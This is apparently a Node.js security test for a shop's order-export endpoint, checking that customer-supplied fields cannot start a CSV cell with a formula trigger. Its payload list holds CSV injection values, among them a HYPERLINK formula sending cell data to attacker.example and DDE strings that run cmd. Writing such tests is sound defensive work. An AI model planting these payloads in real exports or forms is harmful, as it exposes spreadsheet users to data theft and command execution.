'use strict';
// CWE-1236 Improper Neutralization of Formula Elements in a CSV File; ASVS 5.0 V1.2.10 (fields starting with '=', '+',
// '-', '@', tab or NUL are escaped with a single quote when exporting to CSV); OWASP CSV Injection (which also lists
// carriage return as a leading trigger). Customer names,
// shipping cities and checkout notes are typed by strangers at checkout and opened by staff in a spreadsheet. No cell
// of the export may start with a formula trigger; the text itself stays readable (prefixing a quote, or another way
// that keeps the rest of the text, is accepted).
const test = require('node:test');
const assert = require('node:assert');
const { withApp, rowsOf } = require('./_svc.js');

const PAYLOADS = [
  '=HYPERLINK("http://attacker.example/?d="&A1,"Click for refund")',
  '+1+cmd|\' /C calc\'!A0',
  '-2+3+cmd|\' /C notepad\'!A0',
  '@SUM(1+9)*cmd|\' /C calc\'!A0',
  '\t=1+1',
  '\r=1+1',
];
const TRIGGER = /^[=+\-@\t\r\0]/;

test('cells never start with a formula trigger', async () => {
  await withApp(async ({ data, exportOrders }) => {
    for (const [i, payload] of PAYLOADS.entries()) {
      const c = await data.customer('berlin', { name: payload, email: `buyer${i}@example.com` });
      await data.order('berlin', c, { shipping: { name: 'x', line1: 'x', city: payload, postcode: '1', country: 'DE' }, note: payload, placedAt: `2026-11-1${i}T10:00:00.000Z` });
    }
    const res = await exportOrders('berlin:manager', '?from=2026-11-01&to=2026-11-19');
    assert.strictEqual(res.status, 200, res.text.slice(0, 200));
    const { rows } = rowsOf(res.text);
    assert.strictEqual(rows.length, PAYLOADS.length);
    rows.forEach((row, i) => {
      for (const column of ['customer_name', 'ship_city', 'note']) {
        const cell = row[column];
        assert.ok(!TRIGGER.test(cell), `${column} of row ${i} starts with a formula trigger: ${JSON.stringify(cell)}`);
        assert.ok(cell.includes(PAYLOADS[i].slice(1).trim()), `${column} of row ${i} lost its text: ${JSON.stringify(cell)}`);
      }
    });
  });
});
